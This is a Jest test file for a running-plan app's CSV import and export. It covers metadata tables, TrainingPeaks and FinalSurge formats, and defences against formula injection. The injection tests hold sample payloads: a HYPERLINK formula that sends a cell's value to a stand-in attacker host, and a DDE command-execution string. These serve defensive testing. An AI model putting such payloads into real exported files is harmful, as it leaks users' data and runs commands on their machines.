import { parseCsv, workoutsToFinalSurgeCsv, workoutsToRunFlowCsv, workoutsToTrainingPeaksCsv, type ParsedCsvWorkout } from '../csv-parser';

describe('RunFlow CSV metadata', () => {
    it('preserves structured workouts and rejects invalid steps', () => {
        const structuredSteps = { version: 2, source: 'editor', steps: [{ kind: 'work', duration: { type: 'time', seconds: 120 } }] };
        const csv = workoutsToRunFlowCsv([{ date: '2026-01-01', workoutType: 'EASY', name: 'Run', description: '', structuredSteps }]);
        expect(parseCsv(csv).workouts[0].structuredSteps).toEqual(structuredSteps);
        expect(parseCsv(csv.replace('editor', 'invalid')).skipped).toBe(1);
    });

    it('exports a plan metadata table before workout rows', () => {
        const workouts: ParsedCsvWorkout[] = [{
            date: '2026-10-18',
            workoutType: 'RACE',
            phase: 'RACE_WEEK',
            name: 'Race Day',
            description: 'Race Day: 21.1km',
            distanceM: 21097,
            durationS: 6000,
            paceSKm: 284,
            hrZone: 5,
        }];

        const csv = workoutsToRunFlowCsv(workouts, [
            { section: 'Plan', field: 'Generated At', value: '2026-05-27T10:00:00.000Z' },
            { section: 'Heart Rate Zones', field: 'Zone 4 Max', value: 170 },
        ]);

        expect(csv.split('\n')[0]).toBe('section,field,value');
        expect(csv).toContain('"Plan","Generated At","2026-05-27T10:00:00.000Z"');
        expect(csv).toContain('date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone,structured_steps');
    });

    it('imports RunFlow workout rows after a metadata table', () => {
        const csv = [
            'section,field,value',
            '"Plan","Generated At","2026-05-27T10:00:00.000Z"',
            '"Heart Rate Zones","Zone 4 Max","170"',
            '',
            'date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone,structured_steps',
            '2026-10-18,RACE,RACE_WEEK,"Race Day","Race Day: 21.1km",21097,6000,284,5,',
        ].join('\n');

        const result = parseCsv(csv, 'runflow');

        expect(result.errors).toEqual([]);
        expect(result.workouts).toHaveLength(1);
        expect(result.workouts[0]).toMatchObject({
            date: '2026-10-18',
            workoutType: 'RACE',
            phase: 'RACE_WEEK',
            distanceM: 21097,
            durationS: 6000,
            paceSKm: 284,
            hrZone: 5,
        });
    });
});

describe('CSV formula-injection neutralization (export builders)', () => {
    // Cells an attacker controls through plan import (customName/description
    // are stored verbatim) — the exported CSV must never let them evaluate as
    // spreadsheet formulas.
    const malicious: ParsedCsvWorkout = {
        date: '2026-10-18',
        workoutType: 'RACE',
        name: '=HYPERLINK("http://attacker.example/pixel?c="&A2,"View pace chart")',
        description: "=cmd|' /C calc'!A0",
    };

    it('neutralizes formula-leading name/description in all three export formats', () => {
        const cases = [
            workoutsToRunFlowCsv([malicious]),
            workoutsToTrainingPeaksCsv([malicious]),
            workoutsToFinalSurgeCsv([malicious]),
        ];
        for (const csv of cases) {
            // Every quoted cell that begins with a formula trigger carries the
            // apostrophe prefix in the raw bytes…
            expect(csv).toContain('"\'=HYPERLINK(""http://attacker.example/pixel?c=""&A2,""View pace chart"")"');
            expect(csv).toContain("\"'=cmd|' /C calc'!A0\"");
            // …and contains no un-neutralized formula-leading quoted cell.
            expect(csv).not.toMatch(/,"=[^"]/);
        }
    });

    it('neutralizes formula-leading metadata values (goal name)', () => {
        const csv = workoutsToRunFlowCsv([malicious], [
            { section: 'Plan', field: 'Plan Name', value: '=SUM(1+1)*alert(1)' },
        ]);
        expect(csv).toContain('"\'=SUM(1+1)*alert(1)"');
    });

    it('leaves inert cells byte-identical to the old quote-doubling behavior', () => {
        const inert: ParsedCsvWorkout = {
            date: '2026-10-18',
            workoutType: 'RACE',
            name: 'Race Day',
            description: 'Race Day: 21.1km',
        };
        expect(workoutsToRunFlowCsv([inert])).toContain('"Race Day","Race Day: 21.1km"');
        expect(workoutsToTrainingPeaksCsv([inert])).toContain('"Race Day","Race Day: 21.1km"');
        expect(workoutsToFinalSurgeCsv([inert])).toContain('"Race Day","Race Day: 21.1km"');
    });

    it('still roundtrips through parseCsv with formula cells present', () => {
        const csv = workoutsToRunFlowCsv([malicious], [
            { section: 'Plan', field: 'Generated At', value: '2026-05-27T10:00:00.000Z' },
        ]);

        const result = parseCsv(csv, 'runflow');

        expect(result.errors).toEqual([]);
        expect(result.workouts).toHaveLength(1);
        // The apostrophe prefix survives the roundtrip: the parsed value is
        // inert text, never a formula-leading string.
        expect(result.workouts[0].name).toBe("'=HYPERLINK(\"http://attacker.example/pixel?c=\"&A2,\"View pace chart\")");
        expect(result.workouts[0].description).toBe("'=cmd|' /C calc'!A0");
    });

    it('roundtrips TrainingPeaks and FinalSurge exports with formula cells', () => {
        const tp = parseCsv(workoutsToTrainingPeaksCsv([malicious]), 'trainingpeaks');
        const fs = parseCsv(workoutsToFinalSurgeCsv([malicious]), 'finalsurge');

        for (const result of [tp, fs]) {
            expect(result.errors).toEqual([]);
            expect(result.workouts).toHaveLength(1);
            expect(result.workouts[0].name.startsWith("'=")).toBe(true);
            expect(result.workouts[0].description.startsWith("'=")).toBe(true);
        }
    });

    it('parses multiline quoted cells without splitting rows', () => {
        const csv = [
            'date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone',
            '2026-04-01,TEMPO,BUILD,"Tempo Run","Warmup 15m\nMain 20m @ T\nCooldown 10m",10000,2700,270,4',
        ].join('\n');
        const result = parseCsv(csv, 'runflow');
        expect(result.errors).toEqual([]);
        expect(result.workouts).toHaveLength(1);
        expect(result.workouts[0].description).toBe('Warmup 15m\nMain 20m @ T\nCooldown 10m');
    });

    it('caps errors array length while still counting all skipped rows', () => {
        const badRows = Array.from({ length: 150 }, () => 'not-a-date,EASY,BASE,Bad,Desc,5000,1800,360,2');
        const csv = ['date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone', ...badRows].join('\n');
        const result = parseCsv(csv, 'runflow');
        expect(result.skipped).toBe(150);
        expect(result.errors).toHaveLength(100);
    });
});

describe('RunFlow human-export schema, metadata planName, human durations, and run-walk structuredSteps', () => {
    it('auto-detects and parses RunFlow human-export CSV with metadata table and dash placeholders', () => {
        const csv = [
            'section,field,value',
            '"Plan","Plan Name","Cluj Marathon 4K"',
            '"Plan","Target Race","4K"',
            '',
            'Date,Day,Type,Description,Distance (km),Duration,Pace,Phase,Intensity Zone',
            '2026-12-20,Sun,EASY,"8x(300m run / 100m walk)",3.2,26min,7:30/km,BASE,"-"',
            '2026-12-22,Tue,REST,"Rest Day",0,0min,"\'-\'",BASE,"-"',
            '2026-12-27,Sun,LONG_RUN,"Long steady run",4.0,1h 30m,6:00/km,BUILD,Zone 2',
        ].join('\n');

        const result = parseCsv(csv);

        expect(result.errors).toEqual([]);
        expect(result.skipped).toBe(0);
        expect(result.planName).toBe('Cluj Marathon 4K');
        expect(result.metadata).toEqual({
            Plan: {
                'Plan Name': 'Cluj Marathon 4K',
                'Target Race': '4K',
            },
        });
        expect(result.workouts).toHaveLength(3);

        expect(result.workouts[0]).toMatchObject({
            date: '2026-12-20',
            workoutType: 'EASY',
            phase: 'BASE',
            distanceM: 3200,
            durationS: 1560,
            paceSKm: 450,
            hrZone: undefined,
        });

        expect(result.workouts[1]).toMatchObject({
            date: '2026-12-22',
            workoutType: 'REST',
            distanceM: 0,
            durationS: 0,
            paceSKm: undefined,
            hrZone: undefined,
        });

        expect(result.workouts[2]).toMatchObject({
            date: '2026-12-27',
            workoutType: 'LONG_RUN',
            phase: 'BUILD',
            distanceM: 4000,
            durationS: 5400,
            paceSKm: 360,
            hrZone: 2,
        });
    });

    it('synthesizes v2 RepeatGroup structuredSteps from run-walk descriptions when structured_steps is omitted', () => {
        const csv = [
            'date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone',
            '2026-12-20,EASY,BASE,"Run/Walk Progression","8x(300m run / 100m walk) @ 6:45/km",3200,1560,405,',
        ].join('\n');

        const result = parseCsv(csv, 'runflow');

        expect(result.errors).toEqual([]);
        expect(result.workouts).toHaveLength(1);
        const steps = result.workouts[0].structuredSteps as {
            version: number;
            source: string;
            sport: string;
            steps: Array<{
                kind: string;
                times?: number;
                steps?: Array<{ kind: string; duration: { type: string; meters?: number } }>;
            }>;
        };
        expect(steps).toBeDefined();
        expect(steps.version).toBe(2);
        expect(steps.source).toBe('builder');
        expect(steps.sport).toBe('RUN');
        expect(steps.steps).toHaveLength(1);
        expect(steps.steps[0]).toMatchObject({
            kind: 'repeat',
            times: 8,
            steps: [
                { kind: 'work', duration: { type: 'distance', meters: 300 } },
                { kind: 'recovery', duration: { type: 'distance', meters: 100 } },
            ],
        });
    });

    it('does not misparse time-based run-walk descriptions (e.g. 2min/1min) as meters', () => {
        const csv = [
            'date,workout_type,phase,name,description,distance_m,duration_s,pace_s_km,hr_zone',
            '2026-12-20,EASY,BASE,"Timed Run/Walk","8x(2min run / 1min walk)",3200,1440,450,',
        ].join('\n');

        const result = parseCsv(csv, 'runflow');
        expect(result.errors).toEqual([]);
        expect(result.workouts).toHaveLength(1);
        expect(result.workouts[0].structuredSteps).toBeUndefined();
    });

    it('auto-detects TrainingPeaks and FinalSurge CSVs without formatHint', () => {
        const tpCsv = [
            'Date,Title,Description,Type,Total Distance,Total Duration,Target Pace,Target Heart Rate,Notes',
            '2026-12-21,Easy Run,8x(300m run / 100m walk),EASY,3.2,26min,7:30/km,2,',
        ].join('\n');
        const fsCsv = [
            'Date,Activity Type,Workout Name,Description,Planned Distance,Planned Duration,Planned Pace,Planned HR Zone,Notes',
            '2026-12-22,LONG_RUN,Long Run,Steady aerobic run,10,1:00:00,6:00/km,Zone 2,',
        ].join('\n');

        const tpResult = parseCsv(tpCsv);
        expect(tpResult.errors).toEqual([]);
        expect(tpResult.workouts[0]).toMatchObject({
            date: '2026-12-21',
            workoutType: 'EASY',
            name: 'Easy Run',
            distanceM: 3200,
            durationS: 1560,
            paceSKm: 450,
            hrZone: 2,
        });
        expect(tpResult.workouts[0].structuredSteps).toBeDefined();

        const fsResult = parseCsv(fsCsv);
        expect(fsResult.errors).toEqual([]);
        expect(fsResult.workouts[0]).toMatchObject({
            date: '2026-12-22',
            workoutType: 'LONG_RUN',
            name: 'Long Run',
            distanceM: 10000,
            durationS: 3600,
            paceSKm: 360,
            hrZone: 2,
        });
    });
});

describe('CSV fidelity and metadata isolation', () => {
    it('treats metadata section and field names as literal keys', () => {
        const csv = 'section,field,value\nconstructor,name,example\nPlan,__proto__,metadata\ndate,workout_type\n2026-01-01,RIDE';
        const result = parseCsv(csv);
        expect(Object.hasOwn(result.metadata!, 'constructor')).toBe(true);
        expect(result.metadata?.Plan['__proto__']).toBe('metadata');
    });

    it.each([workoutsToTrainingPeaksCsv, workoutsToFinalSurgeCsv])('round-trips exported multiword types and units through %p', serialize => {
        const rows = ['RIDE_INTERVALS', 'OPEN_WATER_SWIM', 'TRANSITION_PRACTICE', 'DOUBLE_DAY'].map(workoutType => ({
            date: '2026-12-18', name: 'A, "B"', description: 'First\nSecond', workoutType, distanceM: 1234, durationS: 420,
        }));
        expect(parseCsv(serialize(rows)).workouts).toMatchObject(rows);
    });
});
